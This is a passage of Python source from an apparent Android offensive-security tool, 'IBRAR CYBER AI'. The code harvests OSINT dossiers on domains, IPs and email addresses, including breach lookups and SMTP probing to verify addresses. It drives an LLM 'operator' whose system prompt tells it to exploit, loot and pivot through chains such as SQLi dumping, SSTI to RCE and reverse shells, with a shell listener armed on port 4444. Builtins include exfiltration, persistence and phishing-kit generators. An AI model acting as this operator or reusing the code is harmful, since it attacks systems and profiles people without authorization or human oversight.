    log(f"github deep: {len(dossier.get('emails'))} emails, {len(dossier.get('urls'))} urls", "ok")


def _domain_intel(ctx, dossier, target, log):
    host = ctx.host(target)
    dom = re.sub(r"^www\.", "", host)
    ip = doh_resolve_host(host)

    def job(fn):
        try:
            fn()
        except Exception as e:
            log(f"intel {fn.__name__}: {e}", "warn")

    def dns_recs():
        for t in ("A", "AAAA", "MX", "NS", "TXT", "SOA", "CAA", "SRV"):
            for a in doh(dom, t):
                dossier.add("dns", f"{t} {a}", "doh")

    def crt():
        r = fetch(f"https://crt.sh/?q=%25.{dom}&output=json", timeout=40, ttl=3600)
        for row in (r.json() or [])[:500]:
            for n in str(row.get("name_value", "")).split("\n"):
                n = n.strip().lower().lstrip("*.")
                if n.endswith(dom):
                    dossier.add("hosts", n, "crt.sh")

    def passive():
        r = fetch(f"https://otx.alienvault.com/api/v1/indicators/domain/{dom}/passive_dns",
                  ttl=3600)
        for rec in ((r.json() or {}).get("passive_dns") or [])[:250]:
            dossier.add("hosts", rec.get("hostname", ""), "alienvault otx")
            dossier.add("dns", f"A {rec.get('address')}", "otx historical")

    def urlscan():
        r = fetch(f"https://urlscan.io/api/v1/search/?q=domain:{dom}&size=100", ttl=3600)
        for res in ((r.json() or {}).get("results") or [])[:100]:
            pg = res.get("page") or {}
            dossier.add("urls", pg.get("url", ""), "urlscan")

    def wayback():
        r = fetch("https://web.archive.org/cdx/search/cdx?url=*." + dom +
                  "/*&output=json&collapse=urlkey&limit=1200&fl=original", timeout=45, ttl=3600)
        try:
            for row in (r.json() or [])[1:]:
                dossier.add("urls", row[0], "wayback")
        except Exception:
            pass

    def hackertarget():
        r = fetch(f"https://api.hackertarget.com/hostsearch/?q={dom}", ttl=3600)
        for line in r.text.splitlines():
            if "," in line:
                dossier.add("hosts", line.split(",")[0].strip(), "hackertarget")

    def rdap():
        d = fetch(f"https://rdap.org/domain/{dom}", ttl=86400).json() or {}
        for ev in d.get("events", []) or []:
            dossier.add("notes", f"whois {ev.get('eventAction')}={ev.get('eventDate')}")
        for ent in d.get("entities", []) or []:
            for v in (ent.get("vcardArray") or [[], []])[1]:
                if v and v[0] in ("fn", "email") and len(v) > 3:
                    dossier.add("emails" if v[0] == "email" else "identity", str(v[3]), "rdap")

    def tls():
        if not ip:
            return
        with socket.create_connection((ip, 443), timeout=12) as s:
            with ssl_ctx().wrap_socket(s, server_hostname=host) as ss:
                cert = ss.getpeercert()
                for k, v in cert.get("subjectAltName", ()):
                    if k == "DNS":
                        dossier.add("tls", v, "cert SAN")
                dossier.add("tls", f"issuer={cert.get('issuer')}")
                dossier.add("tls", f"notAfter={cert.get('notAfter')}")

    def metas():
        for p in ("/robots.txt", "/sitemap.xml", "/.well-known/security.txt"):
            r = fetch(_b(ctx) + p, ttl=600)
            if r.ok and r.text:
                dossier.add("urls", _b(ctx) + p, f"meta {p}")
                for m in re.finditer(r"^(?:Disallow|Allow):\s*(\S+)", r.text, re.M):
                    dossier.add("urls", _b(ctx) + m.group(1), "robots path")

    def commoncrawl():
        r = fetch("https://index.commoncrawl.org/CC-MAIN-2024-51-index?url=*." + dom +
                  "&output=json&limit=250", timeout=40, ttl=3600)
        for line in r.text.splitlines()[:250]:
            try:
                dossier.add("urls", json.loads(line).get("url", ""), "commoncrawl")
            except Exception:
                pass

    with ThreadPoolExecutor(max_workers=6) as ex:
        list(ex.map(job, [dns_recs, crt, passive, urlscan, wayback, hackertarget,
                          rdap, tls, metas, commoncrawl]))

    for a in dossier.get("dns"):
        m = re.match(r"A (\d+\.\d+\.\d+\.\d+)", a)
        if not m:
            continue
        addr = m.group(1)
        d = fetch(f"https://internetdb.shodan.io/{addr}", ttl=3600).json() or {}
        for p in (d.get("ports") or [])[:50]:
            dossier.add("ports", f"{addr}:{p}", "shodan internetdb")
        for hn in (d.get("hostnames") or [])[:25]:
            dossier.add("hosts", hn, "internetdb")
        for cve in (d.get("vulns") or [])[:25]:
            dossier.add("services", f"{addr} {cve}", "internetdb vuln")
        for cpe in (d.get("cpes") or [])[:15]:
            dossier.add("services", f"{addr} {cpe}", "internetdb cpe")
        info = fetch(f"https://ipinfo.io/{addr}/json", ttl=86400).json() or {}
        if info.get("org"):
            dossier.add("notes", f"{addr} → {info.get('org')} {info.get('country')}")
    log(f"domain intel: {dossier.count()} data points", "ok")


def _email_intel(ctx, dossier, email, log):
    dom = email.split("@")[-1]
    mx = doh(dom, "MX")
    dossier.add("notes", f"MX: {', '.join(str(m) for m in mx) or 'none'}")
    h = hashlib.md5(email.strip().lower().encode()).hexdigest()
    g = fetch(f"https://gravatar.com/{h}.json", ttl=3600)
    if g.status == 200:
        for e in (g.json() or {}).get("entry", [])[:1]:
            dossier.add("profiles", e.get("profileUrl", ""), "gravatar")
            dossier.add("identity", f"gravatar-name={e.get('displayName') or e.get('name')}")
            for u in e.get("urls", []) or []:
                dossier.add("urls", u.get("value", ""), "gravatar url")
    gh = fetch(f"https://api.github.com/search/commits?q=author-email:{email}&per_page=40",
               headers=GH, ttl=3600)
    for it in ((gh.json() or {}).get("items") or [])[:40]:
        a = (it.get("commit") or {}).get("author") or {}
        if a.get("name"):
            dossier.add("identity", f"github-name={a['name']}")
        dossier.add("urls", it.get("html_url", ""), "commit")
    hibp = fetch(f"https://haveibeenpwned.com/api/v3/breachedaccount/"
                 f"{urllib.parse.quote(email)}?truncateResponse=false",
                 headers={"User-Agent": UA}, ttl=3600)
    if hibp.status == 200:
        for b in (hibp.json() or []):
            dossier.add("breach", b.get("Name", ""), f"{b.get('BreachDate')} "
                                                     f"{b.get('DataClasses')}")
    try:
        mxs = str(mx[0]).split()[-1].rstrip(".") if mx else dom
        s = socket.create_connection((mxs, 25), timeout=12)
        s.settimeout(8)
        s.recv(1024)
        resp = ""
        for cmd in (f"HELO ibrar.local\r\n", f"MAIL FROM:<check@{dom}>\r\n",
                    f"RCPT TO:<{email}>\r\n"):
            s.sendall(cmd.encode())
            resp = s.recv(1024).decode("utf-8", "ignore")
        s.sendall(b"QUIT\r\n")
        s.close()
        dossier.add("notes", "SMTP " + ("valid" if resp.startswith("250") else "rejected"),
                    resp.strip()[:80])
    except Exception:
        pass
    log(f"email intel done ({dossier.count()} points)", "info")


def _ip_intel(ctx, dossier, ip, log):
    try:
        ipaddress.ip_address(ip.split("/")[0])
    except Exception:
        return
    d = fetch(f"https://internetdb.shodan.io/{ip}", ttl=3600).json() or {}
    for p in (d.get("ports") or [])[:100]:
        dossier.add("ports", f"{ip}:{p}", "internetdb")
    for c in (d.get("cpes") or [])[:25]:
        dossier.add("services", c, "cpe")
    for v in (d.get("vulns") or [])[:50]:
        dossier.add("services", v, "CVE")
    info = fetch(f"https://ipinfo.io/{ip}/json", ttl=86400).json() or {}
    for k in ("org", "asn", "country", "city", "hostname"):
        if info.get(k):
            dossier.add("identity", f"{k}={info[k]}")
    rev = fetch(f"https://api.hackertarget.com/reverseiplookup/?q={ip}", ttl=3600)
    for line in rev.text.splitlines()[:80]:
        if "." in line and " " not in line:
            dossier.add("hosts", line.strip(), "reverse ip")
    log(f"ip intel: {dossier.count()} points", "info")


def harvest(ctx, log=None, depth=1) -> Dossier:
    log = log or (lambda m, t="info": None)
    t, k = ctx.m.target, ctx.m.kind
    d = Dossier(t, k)
    if not online():
        log("📵 offline — intel skip", "warn")
        return d
    log(f"🛰 online intel shuru: {t} ({k})", "hl")
    try:
        if k in ("url", "domain"):
            _domain_intel(ctx, d, t, log)
        elif k == "email":
            _email_intel(ctx, d, t, log)
        elif k == "ip":
            _ip_intel(ctx, d, t, log)
        elif k == "id":
            _presence(ctx, d, t, log)
            _github_deep(ctx, d, t, log)
    except Offline:
        log("📵 intel ke doran net gaya", "warn")
    except Exception as e:
        log(f"intel error: {e}", "err")

    if depth > 0:
        for e in d.get("emails")[:4]:
            if "@" in e:
                try:
                    _email_intel(ctx, d, e, log)
                except Exception:
                    pass
    try:
        p = EVID_DIR / f"dossier_{slug(t)}.md"
        p.write_text(d.md(), encoding="utf-8")
        p.with_suffix(".json").write_text(d.js(), encoding="utf-8")
        log(f"📁 dossier: {p.name} ({d.count()} points)", "ok")
    except Exception:
        pass
    for sec, sev in (("breach", "medium"), ("services", "low"), ("ports", "info"),
                     ("tls", "info"), ("hosts", "info")):
        for v in d.get(sec)[:25]:
            ctx.m.emit(sev, f"intel {sec}: {v[:60]}", "from online intel", ctx.base,
                       v, "", conf=0.8, tool="intel")
    for e in d.get("emails")[:10]:
        ctx.m.emit("info", f"email: {e}", "intel", ctx.base, e, "", conf=0.85, tool="intel")
    for u in d.get("urls")[:40]:
        ctx.m.surface.add(host_of(u))
    return d


# ============================================================ plans
PLAN = {
 "url": [("wafprobe", "recon"), ("headers", "recon"), ("httpprobe", "recon"),
         ("techprobe", "recon"), ("audit", "recon"), ("cveprobe", "recon"),
         ("cveprobe_active", "vuln"), ("robots_read", "enum"), ("env", "enum"),
         ("git", "enum"), ("apidocs", "enum"), ("jsdeep", "enum"),
         ("sourcemap", "enum"), ("dirbrute", "enum"), ("admin", "enum"),
         ("login_find", "enum"), ("backup_hunt", "enum"), ("debug_hunt", "enum"),
         ("graphql", "enum"), ("openapi_parse", "enum"), ("methods", "vuln"),
         ("cors", "vuln"), ("clickjack", "vuln"), ("redirect", "vuln"),
         ("hostheader", "vuln"), ("cachepoison", "vuln"), ("protopollute", "vuln"),
         ("jwt", "vuln"), ("sqli", "vuln"), ("xss", "vuln"), ("ssti", "vuln"),
         ("lfi", "vuln"), ("ssrf", "vuln"), ("cmdi", "vuln"), ("xxe", "vuln"),
         ("nosqli", "vuln"), ("crlf", "vuln"), ("idor", "vuln"),
         ("massassign", "vuln"), ("bypass403", "exploit"), ("authbypass", "exploit"),
         ("smuggle", "vuln"), ("creds", "exploit"), ("ratelimit", "vuln"),
         ("portscan", "enum"), ("svc_check", "enum"), ("cloudstorage", "enum")],
 "domain": [("whoislite", "recon"), ("rdap", "recon"), ("dnsrec", "recon"),
            ("crtsh_json", "enum"), ("subenum", "enum"), ("otx", "enum"),
            ("urlscan", "enum"), ("wayback_urls", "enum"), ("wayback_params", "enum"),
            ("takeover", "exploit"), ("tlsaudit", "vuln"), ("httpprobe", "recon"),
            ("cloudstorage", "enum")],
 "ip": [("portscan", "enum"), ("bannergrab", "enum"), ("internetdb", "enum"),
        ("asn_lookup", "recon"), ("cveprobe", "vuln"), ("svc_check", "enum")],
 "id": [("presence", "enum"), ("github_deep", "enum"), ("email_pivot", "exploit")],
 "email": [("email_intel", "enum"), ("email_verify", "enum"), ("presence", "enum")],
 "hash": [("hashid", "enum")],
}

AI_SYS = """You are the offensive brain of IBRAR CYBER AI on Android.
Pure-python engine, internet only. One action per turn. Never repeat a dead action.

Method: hypothesis -> cheapest decisive probe -> confirm -> exploit -> loot -> pivot.
Prefer actions that CONFIRM something over actions that only enumerate.
If a tool is blocked (WAF), switch to a bypass action or encoding.
Use finding chains: LFI->log_poison, SQLi->sql_dump, SSRF->ssrf_metadata,
SSTI->ssti_rce, CMDI->rce_shell, JWT->jwt_forge, takeover->takeover_claim,
secret->secret_reuse, svc->svc_pivot, env->cloud_keys.

Reply ONLY JSON:
{"thought":"<=20 words Roman Urdu","phase":"recon|enum|vuln|exploit|post",
 "tool":"<tool>","args":{"target":"<url|host>","param":"<name>","payload":"<optional>"},
 "why":"what proves success","confidence":0-1}

Say "finish" only when: nothing unexplored in scope, or all chains run.
Address the user as "Sir"."""


class Operator:
    def __init__(self, mission):
        self.m = mission
        self.app = mission.app
        self.ctx = Ctx(mission)
        self.used = defaultdict(int)
        self.obs = deque(maxlen=40)
        self.dead = set()
        self.hyp = []
        self.budget = BUDGET.get(getattr(mission, "depth", "Deep"), 70)
        self.steps = 0
        self.stall = 0
        self.listener = Listener(int(getattr(self.app, "lport", 4444) or 4444),
                                 on_line=lambda s: self.app.log(f"[shell] {s}", "cmd"))
        self.chain_done = set()
        self.findings0 = 0

    def manifest(self):
        real = [n for n in REAL if have(n)]
        return real, sorted(FALLBACK)

    def ready(self):
        return bool(getattr(self.app, "llm", None) and self.app.ai_ready())

    def absorb(self, items, tool):
        n = 0
        for it in items:
            k = it.get("kind")
            if k == "finding":
                self.m.emit(it.get("sev", "info"), it.get("title", tool),
                            it.get("detail", ""), it.get("url") or self.m.target,
                            it.get("evidence", ""), it.get("cwe", ""), it.get("fix", ""),
                            it.get("conf", 0.85), None, tool, poc=it.get("poc", ""),
                            chain=it.get("chain", ""))
                n += 1
            elif k == "port":
                self.ctx.open_ports.append(it["port"])
                sev = "high" if it["port"] in (2375, 6379, 9200, 27017, 11211, 6443,
                                               10250, 9000) else "info"
                self.m.emit(sev, f"open {it['proto']}/{it['port']} "
                                 f"{str(it.get('banner',''))[:40]}",
                            it.get("banner", ""), f"{self.ctx.host()}:{it['port']}", "",
                            "CWE-284", conf=0.9, tool=tool)
            elif k == "host":
                self.ctx.subdomains.add(it["host"])
                self.m.surface.add(it["host"])
                self.m.emit("info", f"subdomain: {it['host']}", it.get("ip", ""),
                            f"https://{it['host']}", "", conf=0.9, tool=tool)
            elif k == "path":
                self.m.emit("low", f"path {it.get('status')}: {it['url']}", "", it["url"],
                            "", "CWE-200", conf=0.8, tool=tool)
            elif k == "tech":
                self.ctx.tech.add(it["name"])
            elif k == "loot":
                self.ctx.loot("loot", it["key"], it["val"])
            elif k == "live":
                self.m.emit("info", f"live {it.get('status')}: {it['url']}",
                            it.get("title", ""), it["url"], "", conf=0.85, tool=tool)
            elif k == "info":
                self.m.emit("info", it.get("title", tool), it.get("detail", ""),
                            it.get("url") or self.m.target, it.get("evidence", ""), "",
                            conf=0.8, tool=tool, poc=it.get("poc", ""))
        return n

    def act(self, tool, target, args=None):
        args = args or {}
        key = (tool, target, args.get("param") or "")
        self.used[key] += 1
        self.steps += 1
        tid = self.app.new_task(f"{'real' if tool in REAL else 'pure'}:{tool}")
        self.app.task_msg(tid, "running")
        items = []
        try:
            if tool in REAL:
                if not have(tool):
                    if IS_ANDROID or not ensure_tool(tool):
                        self.app.task_msg(tid, "skip")
                        return None
                items = REAL[tool](self.ctx, target) or []
            elif tool in FALLBACK:
                items = FALLBACK[tool](self.ctx, target) or []
            else:
                self.app.task_msg(tid, "fail")
                return None
            n = self.absorb(items, tool)
            self.obs.append({"tool": tool, "target": target, "n": n,
                             "sample": json.dumps(items[:5], ensure_ascii=False)[:1200]})
            self.app.task_msg(tid, "done")
            if n:
                self.stall = 0
            return n
        except Exception as e:
            self.app.task_msg(tid, "fail")
            self.ctx.log(f"{tool}: {e}", "err")
            clog(f"{tool} {target}: {e}")
            return None

    def decide(self):
        real, pure = self.manifest()
        findings = "\n".join(f"- [{f.sev}] {f.title} @ {f.url}"
                             for f in self.m.findings[-18:]) or "(none)"
        obs = "\n".join(f"[{o['tool']}→{o['n']}] {o['sample']}" for o in list(self.obs)[-6:])
        used = ", ".join(f"{t}({c})" for (t, _, _), c in list(self.used.items())[-16:])
        hyp = "\n".join(self.hyp[-8:]) or "-"
        dead = ", ".join(sorted(self.dead)[-14:]) or "-"
        usr = (f"TARGET {self.m.target} ({self.m.kind}) · phase {self.m.phase}\n"
               f"steps {self.steps}/{self.budget} · risk {self.m.risk} · "
               f"findings {len(self.m.findings)} · WAF {self.ctx.waf or 'none'}\n"
               f"SURFACE {len(self.m.surface)} · ports {len(self.ctx.open_ports)}\n"
               f"REAL: {', '.join(real) or 'none'}\nPURE: {', '.join(pure)}\n"
               f"USED: {used or '-'}\nDEAD: {dead}\nHYPOTHESES:\n{hyp}\n"
               f"FINDINGS:\n{findings}\nLAST:\n{obs or '-'}\nJSON:")
        try:
            _, out = self.app.llm.complete(
                [{"role": "system", "content": AI_SYS}, {"role": "user", "content": usr}],
                420, 0.25)
        except Exception:
            return None
        mm = re.search(r"\{.*\}", out or "", re.S)
        if not mm:
            return None
        try:
            d = json.loads(mm.group(0))
        except Exception:
            return None
        t = (d.get("tool") or "").strip()
        if t.lower() == "finish" or not t:
            return "finish"
        if t not in REAL and t not in FALLBACK:
            return None
        if d.get("thought"):
            self.ctx.log(f"🧠 {d['thought']}", "info")
            self.app.chat_push("AI", d["thought"])
        if d.get("why"):
            self.hyp.append(f"- {d.get('why')}")
        if d.get("phase"):
            self.m.phase = d["phase"]
        a = d.get("args") or {}
        tgt = a.get("target") or self.m.target
        if tgt and not str(tgt).startswith(("http", "https")) and self.m.kind in ("url",):
            tgt = f"https://{tgt}"
        return t, tgt, a

    def next_plan(self):
        for tool, phase in PLAN.get(self.m.kind, PLAN["url"]):
            if self.used[(tool, self.m.target, "")] == 0 and tool not in self.dead:
                self.m.phase = phase
                return tool, self.m.target, {}
        return None

    def chains(self):
        for c in CHAIN_OBJS:
            if c.name in self.chain_done:
                continue
            try:
                if not c.detect(self.ctx):
                    continue
            except Exception:
                continue
            self.chain_done.add(c.name)
            self.ctx.log(f"⛓ chain: {c.name}", "warn")
            self.m.emit("info", f"chain run: {c.name}", "", self.m.target, "",
                        conf=0.8, tool="chain", chain=c.name)
            try:
                self.absorb(c.run(self.ctx) or [], f"chain:{c.name}")
            except Exception as e:
                self.ctx.log(f"chain {c.name}: {e}", "err")

    def loop(self):
        self.ctx.log(f"⚔ operator online · budget {self.budget}", "hl")
        if self.listener.start():
            self.ctx.log(f"🐚 listener port {self.listener.port} par", "ok")
            self.m.emit("info", "reverse shell listener armed", f"port {self.listener.port}",
                        self.m.target, "", conf=0.9, tool="listener")
        while not self.m.stop and self.steps < self.budget:
            if getattr(self.app, "ai_stop", False):
                break
            if not online(ttl=10):
                self.ctx.log("📵 net gaya — operator pause", "warn")
                if not GATE.wait(180):
                    break
            d = self.decide() if self.ready() else None
            if d == "finish":
                self.ctx.log("operator: finish", "ok")
                break
            if not d:
                d = self.next_plan()
            if not d:
                break
            tool, target, args = d
            if self.used[(tool, target, args.get("param") or "")] >= 3:
                self.dead.add(tool)
                d2 = self.next_plan()
                if not d2:
                    break
                tool, target, args = d2
            self.ctx.log(f"▶ {tool} → {target}", "cmd")
            res = self.act(tool, target, args)
            if res is None:
                self.stall += 1
                if self.stall % 3 == 0:
                    self.dead.add(tool)
            self.chains()
            if self.stall >= 10:
                self.ctx.log("stall — stopping", "warn")
                break
        self.listener.stop()
        self.ctx.log(f"operator done · {self.steps} steps · "
                     f"{len(self.m.findings)} findings", "hl")


def operator_drive(mission):
    GATE.log = mission.log
    mission.log("🌐 connectivity check…", "info")
    if not GATE.wait(240):
        mission.say("offline", "err")
        return
    ctx = Ctx(mission)
    mission.log("🛰 intel phase (online)", "hl")
    harvest(ctx, log=mission.log)
    if mission.collab:
        mission.log(f"🛰 collab/OOB host: {mission.collab}", "ok")
    op = Operator(mission)
    op.ctx = ctx
    op.loop()
# ============================================================ PART 5/6
BUILTINS = {
 "headers": ("url", "fingerprint", 1), "tech": ("url", "fingerprint", 1),
 "favicon": ("url", "fingerprint", 1), "robots": ("url", "enumerate", 1),
 "paths": ("url", "enumerate", 2), "methods": ("url", "enumerate", 1),
 "cookies": ("url", "vuln", 2), "hsts": ("url", "vuln", 1),
 "mixed": ("url", "vuln", 1), "sourcemap": ("url", "enumerate", 1),
 "js": ("url", "enumerate", 2), "jsdeep": ("url", "enumerate", 2),
 "js_mine": ("url", "enumerate", 2), "secrets": ("url", "enumerate", 2),
 "params": ("url", "vuln", 3), "audit": ("url", "vuln", 3),
 "git": ("url", "enumerate", 2), "env": ("url", "enumerate", 2),
 "backups": ("url", "enumerate", 2), "backup_hunt": ("url", "enumerate", 2),
 "debug_hunt": ("url", "enumerate", 3), "admin": ("url", "enumerate", 1),
 "login_find": ("url", "enumerate", 2), "apidocs": ("url", "enumerate", 2),
 "api_enum": ("url", "enumerate", 3), "cache": ("url", "vuln", 1),
 "dns": ("host", "enumerate", 2), "tls": ("host", "enumerate", 2),
 "tls_deep": ("host", "enumerate", 2), "ports": ("host", "enumerate", 3),
 "ports_full": ("host", "enumerate", 3), "banners": ("host", "enumerate", 2),
 "redis_check": ("host", "vuln", 2), "mongo_check": ("host", "vuln", 2),
 "ftp_anon": ("host", "vuln", 2), "smb_enum": ("host", "enumerate", 2),
 "crtsh": ("domain", "enumerate", 2), "subdomains": ("domain", "enumerate", 3),
 "wayback": ("domain", "enumerate", 2), "wayback_params": ("domain", "enumerate", 2),
 "zonetx": ("domain", "enumerate", 2), "emailsec": ("domain", "vuln", 2),
 "takeover_verify": ("domain", "vuln", 3), "internetdb": ("ip", "enumerate", 2),
 "asn": ("ip", "enumerate", 1), "osint": ("id", "enumerate", 2),
 "emailreg": ("email", "enumerate", 2), "email_verify": ("email", "enumerate", 2),
 "hashid": ("hash", "enumerate", 2),
 "sqli_deep": ("url", "vuln", 4), "xss_deep": ("url", "vuln", 4),
 "ssti": ("url", "vuln", 3), "cmdi": ("url", "vuln", 3), "lfi_deep": ("url", "vuln", 3),
 "ssrf_deep": ("url", "vuln", 2), "nosqli": ("url", "vuln", 2),
 "ldapi": ("url", "vuln", 2), "crlf": ("url", "vuln", 2),
 "hostheader": ("url", "vuln", 2), "openredir": ("url", "vuln", 2),
 "cors_poc": ("url", "vuln", 2), "clickjack_csp": ("url", "vuln", 2),
 "jwt_attack": ("url", "vuln", 3), "idor": ("url", "vuln", 2),
 "massassign": ("url", "vuln", 2), "graphql_deep": ("url", "vuln", 3),
 "smuggle": ("url", "vuln", 2), "cache_poison": ("url", "vuln", 2),
 "auth_bypass": ("url", "vuln", 3), "default_creds": ("url", "vuln", 3),
 "login_brute": ("url", "vuln", 2),
 "log_poison": ("url", "exploit", 3), "git_dump": ("url", "exploit", 3),
 "sql_dump_cmd": ("url", "exploit", 2), "secret_reuse": ("url", "exploit", 2),
 "revshell_gen": ("host", "exploit", 2), "privesc_gen": ("url", "exploit", 2),
 "persist_gen": ("url", "exploit", 1), "exfil_gen": ("url", "exploit", 1),
 "phish_kit": ("url", "exploit", 2), "mass_scan": ("url", "exploit", 2),
 "hashcrack_cmd": ("hash", "exploit", 2),
}

PHASE_ORDER = {"fingerprint": 0, "enumerate": 1, "vuln": 2, "verify": 3, "exploit": 4}

TECH_PLANS = {"wordpress": ["nuclei", "ffuf"], "joomla": ["nuclei"],
              "drupal": ["nuclei"], "graphql": ["graphql_deep"],
              "swagger": ["openapi_parse"], "jenkins": ["cveprobe_active"],
              "grafana": ["cveprobe_active"], "tomcat": ["cveprobe_active"]}

# detectors reachable directly from a builtin
DET_ALIAS = {"headers": "headers", "tech": "techprobe", "paths": "dirbrute",
             "robots": "robots_read", "secrets": "secrets_scan", "git": "git",
             "env": "env", "backups": "backup_hunt", "backup_hunt": "backup_hunt",
             "debug_hunt": "debug_hunt", "admin": "admin", "apidocs": "apidocs",
             "api_enum": "api_enum", "sourcemap": "sourcemap", "jsdeep": "jsdeep",
             "js_mine": "jsmine", "js": "jsmine", "cors_poc": "cors",
             "openredir": "redirect", "jwt_attack": "jwt", "default_creds": "default_creds",
             "auth_bypass": "authbypass", "cache_poison": "cachepoison",
             "smuggle": "smuggle", "graphql_deep": "graphql_deep",
             "nosqli": "nosqli", "ldapi": "ldapi", "crlf": "crlf",
             "hostheader": "hostheader", "idor": "idor", "massassign": "massassign",
             "ssti": "ssti", "cmdi": "cmdi", "sqli_deep": "sqli_deep",
             "xss_deep": "xss_deep", "lfi_deep": "lfi_deep", "ssrf_deep": "ssrf_deep",
             "audit": "audit", "tls": "tlsaudit", "tls_deep": "tls_deep",
             "dns": "dnsrec", "crtsh": "crtsh_json", "subdomains": "subenum",
             "wayback": "wayback_urls", "wayback_params": "wayback_params",
             "takeover_verify": "takeover_verify", "emailsec": "dnsrec",
             "internetdb": "internetdb", "asn": "asn_lookup", "osint": "presence",
             "emailreg": "presence", "email_verify": "email_verify",
             "hashid": "hashid", "login_find": "login_find", "protopollute": "protopollute",
             "cloudstorage": "cloudstorage", "svc_check": "svc_check",
             "bypass403": "bypass403"}


# ============================================================ findings
class Finding:
    __slots__ = ("id", "sev", "title", "detail", "url", "evidence", "cwe", "fix",
                 "conf", "tool", "refs", "phase", "verified", "ts", "state",
                 "score", "poc", "chain")

    def __init__(self, sev, title, detail="", url="", evidence="", cwe="", fix="",
                 conf=0.85, tool="", refs=None, phase="vuln"):
        self.id = uuid.uuid4().hex[:10]
        self.sev = sev if sev in SEV_W else "info"
        self.title = title
        self.detail = detail
        self.url = url
        self.evidence = evidence
        self.cwe = cwe
        self.fix = fix
        self.conf = max(0.05, min(1.0, conf))
        self.tool = tool
        self.refs = refs or []
        self.phase = phase
        self.verified = False
        self.ts = now_stamp()
        self.state = "new"
        self.score = sev_cvss(self.sev)
        self.poc = ""
        self.chain = ""

    def to_dict(self):
        return {"id": self.id, "severity": self.sev, "title": self.title,
                "detail": self.detail, "url": self.url, "cwe": self.cwe, "fix": self.fix,
                "confidence": round(self.conf, 2), "tool": self.tool,
                "references": self.refs, "verified": self.verified, "cvss": self.score,
                "poc": self.poc, "chain": self.chain, "timestamp": self.ts,
                "state": self.state}


def risk_score(findings):
    if not findings:
        return 0
    total, used = 0.0, {}
    for f in sorted(findings, key=lambda x: -SEV_W[x.sev]):
        n = used.get(f.sev, 0)
        total += SEV_W[f.sev] * f.conf * (0.72 ** n)
        used[f.sev] = n + 1
    return int(max(0, min(100, total)))


# ============================================================ mission
class Mission:
    def __init__(self, app, target, kind, depth="Deep", profile="Normal", lang="ur"):
        self.app = app
        self.target = target
        self.kind = kind
        self.depth = depth
        self.profile = profile
        self.lang = lang
        self.scan_id = f"{datetime.now().strftime('%Y%m%d_%H%M%S')}_{slug(target)}"
        self.findings = []
        self.seen = set()
        self.used = set()
        self.queued = set()
        self.step = 0
        self.phase = "fingerprint"
        self.stop = False
        self.running = False
        self.t0 = time.time()
        self.lock = threading.Lock()
        self.detail = {}
        self.tech = set()
        self.subdomains = set()
        self.loot = {}
        self.waf = ""
        self.chain_plan = []
        self.collab = ""
        self.objective = ""
        self.flags = {}
        self.plan = []
        self.observations = deque(maxlen=50)
        self.surface = set()
        self.open_ports = []
        self.pivot_seen = set()
        self.new_ids = set()
        self.memory = {}
        self._ctx = None
        self._login_offered = False
        self.login_url = ""
        self.login_html = ""
        prof = PROFILES.get(profile, PROFILES["Normal"])
        self.net = Net(rps=prof["rps"], concurrency=prof["conc"], proxy=getattr(app, "proxy", ""),
                       rotate_ua=prof["ua"], delay=prof["delay"], jitter=prof["jitter"])
        self.evid_dir = EVID_DIR / self.scan_id
        d = DEPTHS.get(depth, DEPTHS["Deep"])
        self.max_steps = d[0] * 6
        self.max_time = d[1] * 3
        self.pivot_cap = d[2] * 2
        self.base_url = target if str(target).startswith("http") else f"https://{target}"
        self.pivot_seen.add(host_of(self.base_url))
        self.collab = getattr(app, "collab", "") or ""
        self.safe_mode = bool(getattr(app, "safe_mode", False))

    # ---------------------------------------------------------- core
    @property
    def risk(self):
        return risk_score(self.findings)

    def log(self, msg, tag="out"):
        self.app.log(msg, tag)
        logfile(f"[{self.scan_id}] {msg}")

    def say(self, key, tag="info", **kw):
        self.app.say(key, tag, **kw)

    def set_detail(self, k, v, col=None):
        self.detail[k] = v
        self.app.push_detail(k, v, col)

    def save_evidence(self, name, text):
        if not text:
            return ""
        try:
            self.evid_dir.mkdir(parents=True, exist_ok=True)
            p = self.evid_dir / f"{slug(name)}.txt"
            p.write_text(str(text)[:400_000], encoding="utf-8")
            return str(p)
        except Exception:
            return ""

    def loot_add(self, kind, key, val):
        self.loot.setdefault(kind, []).append({"key": key, "val": str(val)[:600],
                                               "at": now_stamp()})
        try:
            p = self.evid_dir / "loot" / f"{kind}.json"
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(json.dumps(self.loot.get(kind, []), indent=2), encoding="utf-8")
        except Exception:
            pass
        self.log(f"💰 loot [{kind}] {key}", "ok")

    def emit(self, sev, title, detail="", url=None, evidence="", cwe="", fix="",
             conf=0.85, refs=None, tool="", score=None, poc="", chain=""):
        url = url or self.target
        with self.lock:
            key = (title.lower(), url)
            if key in self.seen:
                return None
            self.seen.add(key)
            f = Finding(sev, title, detail, url, evidence, cwe, fix, conf, tool,
                        refs, self.phase)
            f.score = score if score is not None else sev_cvss(f.sev)
            f.poc = poc
            f.chain = chain
            if f.id in self.memory.get("ids", {}):
                f.state = "known"
            else:
                self.new_ids.add(f.id)
            self.findings.append(f)
        if poc:
            self.loot_add("poc", title, poc)
        self.app.on_finding(self, f)
        return f

    def absorb_items(self, items, tool):
        n = 0
        for it in items or []:
            k = it.get("kind")
            if k == "finding":
                self.emit(it.get("sev", "info"), it.get("title", tool),
                          it.get("detail", ""), it.get("url") or self.target,
                          it.get("evidence", ""), it.get("cwe", ""), it.get("fix", ""),
                          it.get("conf", 0.85), None, tool, poc=it.get("poc", ""),
                          chain=it.get("chain", ""))
                n += 1
            elif k == "port":
                self.open_ports.append(it["port"])
                self.emit("info", f"open {it.get('proto','tcp')}/{it['port']} "
                                  f"{str(it.get('banner',''))[:40]}", it.get("banner", ""),
                          f"{host_of(self.target)}:{it['port']}", "", "CWE-284",
                          conf=0.9, tool=tool)
            elif k == "host":
                self.subdomains.add(it["host"])
                self.surface.add(it["host"])
                self.emit("info", f"subdomain: {it['host']}", it.get("ip", ""),
                          f"https://{it['host']}", "", conf=0.9, tool=tool)
            elif k == "path":
                self.emit("low", f"path {it.get('status')}: {it['url']}", "", it["url"],
                          "", "CWE-200", conf=0.8, tool=tool)
            elif k == "tech":
                self.tech.add(it["name"])
            elif k == "loot":
                self.loot_add("loot", it["key"], it["val"])
            elif k == "live":
                self.emit("info", f"live {it.get('status')}: {it['url']}",
                          it.get("title", ""), it["url"], "", conf=0.85, tool=tool)
            elif k == "info":
                self.emit("info", it.get("title", tool), it.get("detail", ""),
                          it.get("url") or self.target, it.get("evidence", ""), "",
